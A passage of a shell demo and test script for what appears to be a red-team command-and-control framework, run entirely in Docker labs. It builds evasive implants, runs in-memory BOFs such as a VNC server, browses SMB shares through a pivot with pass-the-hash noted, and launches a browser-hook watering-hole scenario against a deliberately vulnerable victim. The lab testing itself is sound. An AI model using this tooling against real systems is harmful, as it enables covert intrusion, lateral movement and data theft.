        echo -e "    ${C_RED}\xE2\x9C\x97${C_RESET} the VNC BOF never sent an RFB banner to the sink"
        echo -e "      ${C_GRAY}(it needs a live X display inside fld-a-vnc: ${DOCKER} logs fld-a-vnc)${C_RESET}"
        fail=$((fail+1))
    fi

    echo -e "    ${C_GRAY}${pass} passed, ${fail} failed \xC2\xB7 transcript /tmp/rd-bof-stage.log${C_RESET}"
    return 0
}

# ── Evasion Profile Builder: build a rascal, then run it as a peer ──
#
# The builder's "Execute" has always streamed stages honestly, but in the demo it
# could not build: the controller's host-kitgen strategy needs a kitgen on PATH,
# and the operator image had none, so Execute ended at "kitgen not on PATH and
# repo root not found". With kitgen baked in (its Go toolchain travels inside it)
# the card builds for real — and the only convincing proof of that is a binary
# that joins the mesh and answers.
builder_stage() {
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\x9B\xA1 Evasion Profile Builder \xE2\x86\x92 a rascal that joins the mesh${C_RESET}"
    if [ "$KITGEN" != "1" ]; then
        echo -e "    ${C_GRAY}Skipped (KITGEN=0) \xE2\x80\x94 the card is live but Execute will say kitgen is missing.${C_RESET}"
        return 0
    fi
    if ! "$DOCKER" exec fld-a-op sh -c 'command -v kitgen >/dev/null 2>&1'; then
        echo -e "    ${C_YELLOW}!${C_RESET} kitgen is not in the operator image \xE2\x80\x94 skipping ${C_GRAY}(see /tmp/rd-kitgen-build.log)${C_RESET}"
        return 0
    fi

    local pass=0 fail=0
    _rchk() { # <label> <0|1>
        if [ "$2" = "1" ]; then
            echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} $1"; pass=$((pass+1))
        else
            echo -e "    ${C_RED}\xE2\x9C\x97${C_RESET} $1"; fail=$((fail+1))
        fi
    }

    # The SAME request the card posts. alice's pubkey goes in on purpose: without
    # it the builder mints a throwaway keypair and the result would be a rascal
    # nobody in this engagement can command.
    local req job
    req="{\"goos\":\"linux\",\"goarch\":\"${ARCH}\",\"mode\":\"stageless\",\"strategy\":\"host-kitgen\",\"capset\":\"minimal\",\"pubKey\":\"${OPA_PUB}\"}"
    echo -e "    ${C_GRAY}POST /api/evasion/build \xC2\xB7 linux/${ARCH} \xC2\xB7 stageless \xC2\xB7 capset minimal \xC2\xB7 alice's key${C_RESET}"
    job="$(curl -s -m 30 -X POST "http://127.0.0.1:${PORT_A}/api/evasion/build" \
            -H 'Content-Type: application/json' -d "$req" 2>/dev/null \
          | sed -n 's/.*"job":"\([a-f0-9]*\)".*/\1/p' || true)"
    _rchk "the build API accepted the job" "$([ -n "$job" ] && echo 1 || echo 0)"
    if [ -z "$job" ]; then
        echo -e "    ${C_GRAY}0 passed, 1 failed${C_RESET}"
        return 0
    fi

    # Follow the same SSE stream the card renders. A build is ~30-60s here.
    local sse="$DEMO_DIR/evasion-build.sse"
    curl -s -N -m 420 "http://127.0.0.1:${PORT_A}/api/evasion/build/stream?job=${job}" >"$sse" 2>/dev/null || true
    _rchk "the stream reported the compile stage"  "$(grep -q '"stage":"compile"\|"stage":"kitgen"' "$sse" && echo 1 || echo 0)"
    _rchk "the build finished without an error event" "$(grep -q '"type":"error"' "$sse" && echo 0 || echo 1)"
    if grep -q '"type":"error"' "$sse"; then
        sed -n 's/.*"type":"error".*"detail":"\([^"]*\)".*/      \1/p' "$sse" | head -2
        echo -e "    ${C_GRAY}${pass} passed, ${fail} failed \xC2\xB7 stream $sse${C_RESET}"
        return 0
    fi

    local art="$DEMO_DIR/built-by-the-card"
    curl -s -m 120 -o "$art" "http://127.0.0.1:${PORT_A}/api/evasion/build/artifact?job=${job}" 2>/dev/null || true
    local size=0; [ -f "$art" ] && size="$(wc -c <"$art" | tr -d ' ')"
    _rchk "the artifact downloaded ($((size / 1048576)) MB)" "$([ "$size" -gt 1000000 ] && echo 1 || echo 0)"
    if [ "$size" -le 1000000 ]; then
        echo -e "    ${C_GRAY}${pass} passed, ${fail} failed${C_RESET}"
        return 0
    fi
    chmod +x "$art"
    # An ELF, for the architecture that was asked for — not a text error page.
    local magic; magic="$(head -c 4 "$art" | od -An -tx1 | tr -d ' \n' || true)"
    _rchk "it is an ELF binary (magic 7f454c46)" "$([ "$magic" = "7f454c46" ] && echo 1 || echo 0)"

    # The real proof: start it with this mesh's PSK and let it find the anchor.
    local boot
    boot="/dns4/fld-a-op/tcp/4001/p2p/$("$DOCKER" logs fld-a-op 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1)"
    "$DOCKER" rm -f fld-a-built >/dev/null 2>&1 || true
    "$DOCKER" run -d --name fld-a-built --network "$NET_A" \
        -v "$DEMO_DIR:/built:ro" --entrypoint /built/built-by-the-card "$(IMAGE)" \
        --discovery dht --bootstrap "$boot" --psk "$PSK_A" --debug >/dev/null 2>&1 || true
    local builtpeer="" i=0
    while [ "$i" -lt 30 ]; do
        builtpeer="$("$DOCKER" logs fld-a-built 2>&1 | sed -n 's/.*Node started: \([0-9A-Za-z]*\).*/\1/p' | head -1 || true)"
        [ -n "$builtpeer" ] && break
        i=$((i + 1)); sleep 1
    done
    _rchk "the built rascal started" "$([ -n "$builtpeer" ] && echo 1 || echo 0)"
    if [ -z "$builtpeer" ]; then
        echo -e "      ${C_GRAY}$("$DOCKER" logs fld-a-built 2>&1 | tail -2 | tr '\n' ' ')${C_RESET}"
        echo -e "    ${C_GRAY}${pass} passed, ${fail} failed${C_RESET}"
        return 0
    fi
    # Wait for it to find the anchor and show up in alice's peer list. A fixed
    # sleep was wrong here: DHT bootstrap took 8s on one run and over 20 on the
    # next, and the stage then reported a failure that was only impatience.
    #
    # The match is on the LIST LINE ("  - <peer>"), not on the id anywhere in the
    # transcript — the controller's own "Peer <id> not found" error contains the
    # id too, so a loose grep passed while nothing had joined at all.
    local out="" joined=0 i=0
    while [ "$i" -lt 40 ]; do
        out="$("$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
peers
exit
EOF
)"
        out="$(printf '%s' "$out" | sed 's/\x1b\[[0-9;]*m//g')"
        if printf '%s' "$out" | pmatch -E "^[[:space:]]*-[[:space:]]+${builtpeer}$"; then
            joined=1; break
        fi
        i=$((i + 1)); sleep 2
    done
    _rchk "alice sees it in her peer list ($((i * 2))s to join)" "$joined"

    out="$("$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
use ${builtpeer}
info
exit
EOF
)"
    out="$(printf '%s' "$out" | sed 's/\x1b\[[0-9;]*m//g')"
    printf '%s' "$out" > /tmp/rd-builder-stage.log
    # It answers alice, which only works because her pubkey was baked in by the
    # card — a rascal built with the builder's own throwaway key would refuse.
    _rchk "it accepts alice's signed commands" \
        "$(printf '%s' "$out" | pmatch -iE "hostname|^ *OS:|Arch:" && echo 1 || echo 0)"
    # And the capability profile the card asked for actually took effect.
    _rchk "it reports the capset the card asked for (minimal)" \
        "$(printf '%s' "$out" | pmatch -i "Profile: *minimal" && echo 1 || echo 0)"

    echo -e "    ${C_GRAY}${pass} passed, ${fail} failed \xC2\xB7 peer ${builtpeer} \xC2\xB7 transcript /tmp/rd-builder-stage.log${C_RESET}"
    return 0
}

# ── The multi-operator collaboration plane (pkg/opchat), measured ──
#
# Two operators on one mesh is easy to claim and easy to get wrong, because a
# console that shows its OWN message back proves nothing. So every check here is
# cross-console: alice posts, CAROL reads; carol posts, ALICE reads. And the
# boundary is checked in the same breath — bob is on mesh B with a different PSK,
# so he must receive nothing at all.
multiop_stage() {
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\x91\xA5 Multi-operator plane (live: alice + carol on mesh A)${C_RESET}"
    if ! "$DOCKER" ps --format '{{.Names}}' | pmatch '^fld-a-op2$'; then
        echo -e "    ${C_YELLOW}!${C_RESET} carol's console is not running \xE2\x80\x94 skipping ${C_GRAY}(check '${DOCKER} logs fld-a-op2')${C_RESET}"
        return 0
    fi

    local pass=0 fail=0
    _mchk() { # <label> <0|1>
        if [ "$2" = "1" ]; then
            echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} $1"; pass=$((pass+1))
        else
            echo -e "    ${C_RED}\xE2\x9C\x97${C_RESET} $1"; fail=$((fail+1))
        fi
    }
    # Distinct, searchable markers so a stale message cannot pass for a fresh one.
    local tag="fld$$"
    local from_alice="alice-to-carol-${tag}"
    local from_carol="carol-to-alice-${tag}"

    curl -s -m 20 -X POST "http://127.0.0.1:${PORT_A}/api/chat" \
        -H 'Content-Type: application/json' -d "{\"text\":\"${from_alice}\"}" >/dev/null 2>&1 || true
    curl -s -m 20 -X POST "http://127.0.0.1:${PORT_C}/api/chat" \
        -H 'Content-Type: application/json' -d "{\"text\":\"${from_carol}\"}" >/dev/null 2>&1 || true
    sleep 6

    local a_view c_view b_view
    a_view="$(curl -s -m 20 "http://127.0.0.1:${PORT_A}/api/chat" 2>/dev/null || true)"
    c_view="$(curl -s -m 20 "http://127.0.0.1:${PORT_C}/api/chat" 2>/dev/null || true)"
    b_view="$(curl -s -m 20 "http://127.0.0.1:${PORT_B}/api/chat" 2>/dev/null || true)"
    printf '%s\n---carol---\n%s\n---bob---\n%s\n' "$a_view" "$c_view" "$b_view" > /tmp/rd-multiop-stage.log

    # The two that matter: each operator sees the OTHER one's message.
    _mchk "carol receives alice's message" \
        "$(printf '%s' "$c_view" | pmatch "$from_alice" && echo 1 || echo 0)"
    _mchk "alice receives carol's message" \
        "$(printf '%s' "$a_view" | pmatch "$from_carol" && echo 1 || echo 0)"
    # Attribution: a shared channel that cannot say who spoke is not collaboration.
    _mchk "messages carry their author's label" \
        "$(printf '%s' "$c_view" | pmatch -i 'alice' && echo 1 || echo 0)"
    # Presence: both operators in the roster, from carol's side.
    _mchk "the presence roster lists both operators" \
        "$(printf '%s' "$c_view" | pmatch -i 'carol' && printf '%s' "$c_view" | pmatch -i 'alice' && echo 1 || echo 0)"
    # The boundary, in the same measurement: mesh B is a different PSK and
    # therefore a different pnet, so bob's console must not have received either.
    _mchk "bob (mesh B) receives NEITHER message \xE2\x80\x94 the PSK boundary holds" \
        "$(printf '%s' "$b_view" | pmatch -E "${from_alice}|${from_carol}" && echo 0 || echo 1)"

    # The terminal's own view of the same plane. The roster arrives asynchronously,
    # so the session is held open — a short-lived controller prints an empty
    # roster and that would look like a missing feature rather than impatience.
    local roster
    roster="$("$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c \
        'cat - <(sleep 8; echo exit) | controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
operator roster
EOF
)"
    roster="$(printf '%s' "$roster" | LC_ALL=C sed 's/\x1b\[[0-9;]*m//g')"
    printf '\n---operator roster (alice)---\n%s\n' "$roster" >> /tmp/rd-multiop-stage.log
    _mchk "alice's terminal roster lists carol as key-verified" \
        "$(printf '%s' "$roster" | pmatch 'carol' && printf '%s' "$roster" | pmatch 'verified' && echo 1 || echo 0)"

    # And the rascals in between relay the topic without being able to read it:
    # they hold no operator key. Absence in a DEBUG log is weaker evidence than a
    # decryption failure, so it is labelled for what it is.
    local relay_log
    relay_log="$("$DOCKER" logs fld-a-r1 2>&1 | tail -400 || true)"
    _mchk "the relaying rascal's debug log never shows the plaintext" \
        "$(printf '%s' "$relay_log" | pmatch -E "${from_alice}|${from_carol}" && echo 0 || echo 1)"

    echo -e "    ${C_GRAY}${pass} passed, ${fail} failed \xC2\xB7 carol's console http://127.0.0.1:${PORT_C} \xC2\xB7 transcript /tmp/rd-multiop-stage.log${C_RESET}"
    return 0
}

# ── The SMB segment: its own CIDR, reachable only through the pivot ──
#
# The claim under test is REACHABILITY, not that a Samba container exists. So the
# first check is a negative one: the console must fail to dial the fileserver,
# because it has no interface on ${SEG_CIDR} at all. Everything after that goes
# through the pivot.
smb_stage() {
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\x97\x84 SMB segment (live: ${NET_SEG} ${SEG_CIDR}, via one pivot)${C_RESET}"
    if [ "$SMB" != "1" ]; then
        echo -e "    ${C_GRAY}Skipped (SMB=0).${C_RESET}"
        return 0
    fi
    if [ -z "${SMB_PIVOT_PEER:-}" ] || [ -z "${SMB_TARGET_IP:-}" ]; then
        echo -e "    ${C_YELLOW}!${C_RESET} no pivot peer or target address \xE2\x80\x94 skipping ${C_GRAY}(check '${DOCKER} logs fld-a-smbpivot')${C_RESET}"
        return 0
    fi

    local pass=0 fail=0
    _schk() { # <label> <0|1>
        if [ "$2" = "1" ]; then
            echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} $1"; pass=$((pass+1))
        else
            echo -e "    ${C_RED}\xE2\x9C\x97${C_RESET} $1"; fail=$((fail+1))
        fi
    }

    # 1. The isolation. socat rather than ping: a TCP connect to 445 is the thing
    #    the SMB client would actually do, and ICMP being filtered would prove
    #    nothing either way.
    local probe="socat -T3 -u TCP:${SMB_TARGET_IP}:445,connect-timeout=3 /dev/null"
    _schk "alice's console canNOT reach ${SMB_TARGET_IP}:445 (no interface on the segment)" \
        "$("$DOCKER" exec fld-a-op sh -c "$probe" >/dev/null 2>&1 && echo 0 || echo 1)"
    # 2. The pivot can — same probe, different vantage point.
    _schk "the pivot CAN reach it (dual-homed: mesh A + ${NET_SEG})" \
        "$("$DOCKER" exec fld-a-smbpivot sh -c "$probe" >/dev/null 2>&1 && echo 1 || echo 0)"

    # 3. The SMB Browser's own API, peer mode, through that pivot.
    local shares ls_out
    shares="$(curl -s -m 60 --get "http://127.0.0.1:${PORT_A}/api/smb/shares" \
        --data-urlencode "id=${SMB_PIVOT_PEER}" --data-urlencode "host=${SMB_TARGET_IP}" \
        --data-urlencode "user=${SMB_USER}" --data-urlencode "secret=${SMB_PASS}" 2>/dev/null || true)"
    ls_out="$(curl -s -m 60 --get "http://127.0.0.1:${PORT_A}/api/smb/ls" \
        --data-urlencode "id=${SMB_PIVOT_PEER}" --data-urlencode "host=${SMB_TARGET_IP}" \
        --data-urlencode "user=${SMB_USER}" --data-urlencode "secret=${SMB_PASS}" \
        --data-urlencode "share=share" --data-urlencode "path=" 2>/dev/null || true)"
    printf 'shares:\n%s\n\nls:\n%s\n' "$shares" "$ls_out" > /tmp/rd-smb-stage.log

    _schk "the SMB Browser lists the share through the pivot" \
        "$(printf '%s' "$shares" | pmatch '"share"' && echo 1 || echo 0)"
    # Assert the share's CONTENT, not just a 200: the seeded tree is known, so a
    # reply that parses but carries nothing would otherwise pass.
    _schk "it reads the share's seeded contents (README.txt, reports, loot)" \
        "$(printf '%s' "$ls_out" | pmatch 'README.txt' && printf '%s' "$ls_out" | pmatch 'reports' && echo 1 || echo 0)"
    _schk "neither reply carries an error" \
        "$(printf '%s\n%s' "$shares" "$ls_out" | pmatch '"error"' && echo 0 || echo 1)"

    # 4. The pinned CIDR is what makes `route probe` say something definite: the
    #    hop's own routing table is read (a file read, no packets) and must name
    #    the segment. Without a pinned subnet this would be another 172.x /16.
    local probe_out
    probe_out="$("$DOCKER" exec -i -e MESH_PSK="$PSK_A" fld-a-op sh -c 'controller --audit "" 2>&1' <<EOF || true
sign -path /op.key
route probe ${SMB_PIVOT_PEER}
exit
EOF
)"
    probe_out="$(printf '%s' "$probe_out" | sed 's/\x1b\[[0-9;]*m//g')"
    printf '\nroute probe:\n%s\n' "$probe_out" >> /tmp/rd-smb-stage.log
    local segnet="${SEG_CIDR%/*}"; segnet="${segnet%.*}"
    _schk "route probe finds the segment in the pivot's own routing table (${segnet}.x)" \
        "$(printf '%s' "$probe_out" | pmatch "$segnet" && echo 1 || echo 0)"

    echo -e "    ${C_GRAY}${pass} passed, ${fail} failed \xC2\xB7 transcript /tmp/rd-smb-stage.log${C_RESET}"
    return 0
}

intel_stage() {
    if [ "$INTEL" != "1" ]; then
        echo -e "  ${C_GRAY}Intel feeds: skipped (INTEL=0) — the corpus stays empty.${C_RESET}"
        return 0
    fi
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\x93\xA1 Threat-intel feeds${C_RESET}"
    echo -e "    ${C_YELLOW}\xE2\x9A\xA0 This fetches ~28 public feeds from THIS machine (direct egress,${C_RESET}"
    echo -e "    ${C_YELLOW}attributable to your IP). INTEL=0 skips it; the rest of the demo is${C_RESET}"
    echo -e "    ${C_YELLOW}self-contained.${C_RESET}"

    local out
    out="$(printf 'intel refresh\n' | timeout 300 "$DOCKER" exec -i fld-a-op sh -c \
        "cat - <(sleep 12; echo quit) | timeout 290 controller -engagement $SEED_ENGAGEMENT 2>&1" \
        2>/dev/null | sed 's/\x1b\[[0-9;]*m//g')" || true

    local line
    line="$(printf '%s' "$out" | grep -E 'refreshed in|new items' | tr -s ' ' | tr '\n' ' ' || true)"
    if [ -n "$line" ]; then
        echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} ${line}"
        # Per-source failures matter more than the totals: a feed that moved or
        # started serving HTML should be visible here, not discovered later.
        #
        # `|| true` IS LOAD-BEARING. This script runs under `set -euo pipefail`,
        # and a grep that matches nothing exits 1 — so the first version of this
        # line killed the whole demo precisely WHEN EVERY FEED SUCCEEDED. A
        # failure mode that only appears on success is worth a comment.
        local fails
        fails="$(printf '%s' "$out" | grep -E '^[[:space:]]+FAIL' | head -6 || true)"
        if [ -n "$fails" ]; then
            printf '%s\n' "$fails" | while IFS= read -r f; do
                echo -e "    ${C_YELLOW}${f}${C_RESET}"
            done
        fi
    else
        echo -e "    ${C_YELLOW}\xE2\x80\xA2 the refresh produced no summary line — the corpus may be empty.${C_RESET}"
        echo -e "    ${C_GRAY}Check with: $DOCKER exec -it fld-a-op controller … then \`intel\`${C_RESET}"
    fi
}

# hooks_stage runs the browser-hook / watering-hole scenario by invoking the
# existing script. Its failure is REPORTED, not fatal: the mesh above is useful
# on its own, and a demo that refuses to finish because one scenario's victim
# container could not start would hide everything that did work.
hooks_stage() {
    if [ "$HOOKS" != "1" ]; then
        echo -e "  ${C_GRAY}Browser hooks: skipped (HOOKS=0).${C_RESET}"
        return 0
    fi
    local script="$ROOT/scripts/browser-hook-demo.sh"
    [ -x "$script" ] || { echo -e "  ${C_YELLOW}• $script is not executable — skipping hooks.${C_RESET}"; return 0; }
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\xA7\xA9 In-memory BOFs${C_RESET}   ${C_GRAY}on the cgo rascal fld-a-vnc${C_RESET}"
    if [ "$BOFS" = "1" ]; then
        echo -e "    ${C_GRAY}64 BusyBOF tools, pipe chains and the VNC server BOF all load, relocate and${C_RESET}"
        echo -e "    ${C_GRAY}run from memory. Terminal: ${C_RESET}busybof list \xC2\xB7 busybof bf-cat /etc/hostname \xC2\xB7 busybof bf-ls / | bf-grep etc"
        echo -e "    ${C_GRAY}Long-lived BOFs hold the implant's ONE slot: ${C_RESET}vncbof ${VNC_OS_TOKEN} bind 0.0.0.0 5900 120${C_GRAY} bounds that.${C_RESET}"
    else
        echo -e "    ${C_GRAY}Skipped (BOFS=0).${C_RESET}"
    fi
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\x9B\xA1 Evasion Profile Builder${C_RESET}   ${C_GRAY}Tools \xE2\x96\xBE \xE2\x86\x92 \xF0\x9F\x9B\xA1 Evasion${C_RESET}"
    if [ "$KITGEN" = "1" ]; then
        echo -e "    ${C_GRAY}kitgen is baked into the operator image (its Go toolchain travels inside it),${C_RESET}"
        echo -e "    ${C_GRAY}so Execute builds a real rascal in-container \xE2\x80\x94 no repo, no network needed.${C_RESET}"
        echo -e "    ${C_GRAY}Paste alice's pubkey into ${C_RESET}Signing key${C_GRAY} and the result joins THIS mesh.${C_RESET}"
    else
        echo -e "    ${C_GRAY}Skipped (KITGEN=0): the card is live, but Execute reports kitgen missing.${C_RESET}"
    fi
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}\xF0\x9F\xAA\x9D Browser hooks / watering hole${C_RESET}"
    # The victim browser PUBLISHES its DevTools endpoint on the host, so a port
    # somebody else already owns takes the whole scenario down with it.
    #
    # MEASURED, NOT HYPOTHETICAL: a leftover CDP container holding 9333 made
    # docker refuse the victim outright — "Bind for 0.0.0.0:9333 failed: port is
    # already allocated" — and this stage reported "could not start
    # hook-demo-victim" while everything else in the demo was fine. The sites
    # never got deployed and the hook never ran, for a reason that had nothing
    # to do with the scenario.
    #
    # So pick a free port the same way evasion_station does, and PRINT the one
    # that was chosen: a demo that quietly moves its URL is worse than one that
    # says where it went. CDP_BRIDGE from the environment is still honoured as
    # the starting point.
    HOOK_CDP="$(pick_free_port "${CDP_BRIDGE:-9333}")"
    if [ "$HOOK_CDP" != "${CDP_BRIDGE:-9333}" ]; then
        echo -e "    ${C_GRAY}DevTools port ${CDP_BRIDGE:-9333} is taken \xE2\x80\x94 using ${C_RESET}${HOOK_CDP}${C_GRAY}.${C_RESET}"
    fi
    # The two lab sites are published on the host as well, so the watering hole and
    # the support desk can be OPENED rather than only asserted. Same free-port rule,
    # and loopback-only inside the hook script: hookvictim is deliberately vulnerable.
    HOOK_SITE="$(pick_free_port "${SITE_BRIDGE:-8080}")"
    if [ "$HOOK_SITE" != "${SITE_BRIDGE:-8080}" ]; then
        echo -e "    ${C_GRAY}Site port ${SITE_BRIDGE:-8080} is taken \xE2\x80\x94 using ${C_RESET}${HOOK_SITE}${C_GRAY}.${C_RESET}"
    fi
    echo -e "    ${C_GRAY}Running scripts/browser-hook-demo.sh on top of this stack\xE2\x80\xA6${C_RESET}"
    local log="$DEMO_DIR/hook-demo.log"
    if DOCKER="$DOCKER" IMG="$(IMAGE)" CDP_BRIDGE="$HOOK_CDP" SITE_BRIDGE="$HOOK_SITE" "$script" >"$log" 2>&1; then
        # Same `set -e` trap as above: a tally line that is not there must not
        # end the demo that just succeeded.
        local tally
        tally="$(grep -E '^[0-9]+/[0-9]+ ' "$log" | tail -1 || true)"
        [ -n "$tally" ] || tally="$(grep -iE 'passed|checks' "$log" | tail -1 || true)"
        echo -e "    ${C_GREEN}\xE2\x9C\x93${C_RESET} ${tally:-hook scenario completed}  ${C_GRAY}(log: $log)${C_RESET}"
    else
        echo -e "    ${C_YELLOW}\xE2\x80\xA2 the hook scenario did not complete \xE2\x80\x94 the mesh above is unaffected.${C_RESET}"
        local lastlines
        lastlines="$(tail -4 "$log" 2>/dev/null || true)"
        if [ -n "$lastlines" ]; then
            printf '%s\n' "$lastlines" | while IFS= read -r l; do
                echo -e "    ${C_GRAY}${l}${C_RESET}"
            done
        fi
        echo -e "    ${C_GRAY}Full log: $log${C_RESET}"
    fi
}

print_vnc_recipe() {
    [ "$VNC_NODE" = "1" ] || return 0
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🖥  In-memory VNC-server BOF (browser viewer)${C_RESET}"
    echo -e "    ${C_GRAY}Each mesh carries its own VNC target. From that mesh's operator UI:${C_RESET}"
    echo -e "    ${C_GRAY}1.${C_RESET} Right-click the ${C_CYAN}fld-<a|b>-vnc${C_RESET} peer → ${C_CYAN}🖥 VNC Viewer (in-mem)${C_RESET}"
    echo -e "    ${C_GRAY}2.${C_RESET} Pick platform ${C_CYAN}${VNC_OS_TOKEN}${C_RESET} → ${C_CYAN}⚡ Open viewer${C_RESET} — the Xvfb desktop streams from rascal memory."
    [ -n "${VNC_PEER_a:-}" ] && echo -e "    ${C_GRAY}CLI (mesh A): ${DOCKER} exec -it fld-a-op controller → use ${VNC_PEER_a} → vncbof ${VNC_OS_TOKEN} bind 0.0.0.0 5900${C_RESET}"
    [ -n "${VNC_PEER_b:-}" ] && echo -e "    ${C_GRAY}CLI (mesh B): ${DOCKER} exec -it fld-b-op controller → use ${VNC_PEER_b} → vncbof ${VNC_OS_TOKEN} bind 0.0.0.0 5900${C_RESET}"
    [ "$ARCH" = "amd64" ] && echo -e "  ${C_YELLOW}⚠  amd64: the ELF loader carries a documented abs-32 relocation rest-gap; arm64 is the clean path.${C_RESET}"
    echo ""
}

print_witness_recipe() {
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}📸 GoWitness (Recon ▸ Screenshots)${C_RESET}"
    echo -e "    ${C_GRAY}In either operator UI: ${C_CYAN}Recon${C_GRAY} card → ${C_CYAN}Screenshots${C_GRAY} tab → enter URLs → Capture.${C_RESET}"
    echo -e "    ${C_GRAY}Shots come back inline (base64, nothing saved to disk); 'Save to engagement' persists one.${C_RESET}"
    echo ""
}

print_multiop_recipe() {
    "$DOCKER" ps --format '{{.Names}}' | pmatch '^fld-a-op2$' || return 0
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}👥 Multi-operator (alice + carol share mesh A)${C_RESET}"
    echo -e "    ${C_GRAY}Open BOTH consoles side by side: ${C_CYAN}:${PORT_A}${C_GRAY} (alice) and ${C_CYAN}:${PORT_C}${C_GRAY} (carol).${C_RESET}"
    echo -e "    ${C_GRAY}1. Either console's chat panel — a message appears in the other within seconds,${C_RESET}"
    echo -e "    ${C_GRAY}   attributed to its author (the label is baked in with the pubkey, not typed).${C_RESET}"
    echo -e "    ${C_GRAY}2. Both operators see the SAME peers and share the engagement store.${C_RESET}"
    echo -e "    ${C_GRAY}3. The chat is group-sealed: the relay rascals carry the topic and cannot read it${C_RESET}"
    echo -e "    ${C_GRAY}   — they hold no operator key. ${C_BOLD}Chat is UI-only${C_RESET}${C_GRAY}; the terminal shows the roster:${C_RESET}"
    echo -e "    ${C_GRAY}   ${C_RESET}operator roster${C_GRAY} → both operators with ✓ verified + their key IDs · ${C_RESET}operator info${C_GRAY} → \"2 present\"${C_RESET}"
    echo -e "    ${C_GRAY}4. The boundary: bob on ${C_CYAN}:${PORT_B}${C_GRAY} receives none of it. Different PSK, different pnet.${C_RESET}"
    echo ""
}

print_smb_recipe() {
    [ "$SMB" = "1" ] || return 0
    [ -n "${SMB_PIVOT_PEER:-}" ] || return 0
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🗄 SMB Browser across a segment boundary${C_RESET}"
    echo -e "    ${C_GRAY}${NET_SEG} ${SEG_CIDR} holds ${C_CYAN}fld-smb-target${C_GRAY} (${SMB_TARGET_IP}) and NOTHING else of ours.${C_RESET}"
    echo -e "    ${C_GRAY}Neither console has an interface there — ${C_CYAN}fld-a-smbpivot${C_GRAY} is dual-homed and is the only way in.${C_RESET}"
    echo -e "    ${C_GRAY}1. alice's console → ${C_CYAN}Tools ▾ → 🗄 SMB Browser${C_GRAY} → ${C_CYAN}⚡ Prefill${C_GRAY} (the pivot preset is seeded).${C_RESET}"
    echo -e "    ${C_GRAY}2. Dual-pane browse of ${C_CYAN}${SMB_TARGET_IP}\\share${C_GRAY} — README.txt, reports/, loot/ — and copy either way.${C_RESET}"
    echo -e "    ${C_GRAY}   Creds for the lab: ${C_CYAN}${SMB_USER}${C_GRAY} / ${C_CYAN}${SMB_PASS}${C_GRAY}. Pass-the-hash works too (NTLMv2 only).${C_RESET}"
    echo -e "    ${C_GRAY}3. Prove the boundary yourself:${C_RESET}"
    echo -e "       ${C_GRAY}${DOCKER} exec fld-a-op       socat -T3 -u TCP:${SMB_TARGET_IP}:445,connect-timeout=3 /dev/null  → FAILS${C_RESET}"
    echo -e "       ${C_GRAY}${DOCKER} exec fld-a-smbpivot socat -T3 -u TCP:${SMB_TARGET_IP}:445,connect-timeout=3 /dev/null  → works${C_RESET}"
    echo -e "    ${C_GRAY}4. ${C_CYAN}route probe ${SMB_PIVOT_PEER}${C_GRAY} reads the pivot's own routing table and names${C_RESET}"
    echo -e "    ${C_GRAY}   ${SEG_CIDR} — pinned on purpose, so the segment's address space is a fact.${C_RESET}"
    echo ""
}

print_capset_recipe() {
    [ "$MIN_NODE" = "1" ] || return 0
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🎚  Capability profiles${C_RESET}"
    echo -e "    ${C_GRAY}Mesh A carries ${C_CYAN}fld-a-min${C_GRAY} — the same source built with the ${C_CYAN}minimal${C_GRAY} capset${C_RESET}"
    echo -e "    ${C_GRAY}(core + bof; recon/lateral/media/tap/relay/creds/cloud/vmloot/mail/netintel/ioring OUT).${C_RESET}"
    echo -e "    ${C_GRAY}1. ${C_CYAN}info${C_GRAY} on that peer → \"Profile: minimal / Caps: core,bof\".${C_RESET}"
    echo -e "    ${C_GRAY}2. A gated command (${C_CYAN}harvest${C_GRAY}, ${C_CYAN}vmloot${C_GRAY}, ${C_CYAN}recon${C_GRAY}) answers with an honest${C_RESET}"
    echo -e "    ${C_GRAY}   capability stub naming the group + the --via way out — never \"unknown command\".${C_RESET}"
    echo -e "    ${C_GRAY}3. A kept one (${C_CYAN}bof-list${C_GRAY}, ${C_CYAN}ls${C_GRAY}, ${C_CYAN}socks${C_GRAY}) works as usual.${C_RESET}"
    echo -e "    ${C_GRAY}4. Doctrine: run the capability on a wider peer and route the NETWORK path${C_RESET}"
    echo -e "    ${C_GRAY}   through the sensitive one — ${C_CYAN}use <full-peer>${C_GRAY} then ${C_CYAN}… --via <min-peer>${C_RESET}"
    echo -e "    ${C_GRAY}Build one yourself: ${C_CYAN}kitgen generate --capset minimal|sleeper${C_GRAY}, or the Evasion${C_RESET}"
    echo -e "    ${C_GRAY}Builder's ${C_CYAN}Capability profile${C_GRAY} card. ${C_CYAN}kitgen profiles${C_GRAY} lists them all.${C_RESET}"
    echo ""
}

print_ovl_recipe() {
    [ "${OVL_NODES:-0}" -gt 0 ] && [ -n "${OVL_URI:-}" ] || return 0
    echo ""
    echo -e "  ${C_BOLD}${C_CYAN}🌳  Ratatoskr overlay (mesh A)${C_RESET}"
    echo -e "    ${C_GRAY}Mesh A is now MIXED: alice's anchor runs ${C_CYAN}-transport ovl+tcp${C_GRAY} and bridges${C_RESET}"
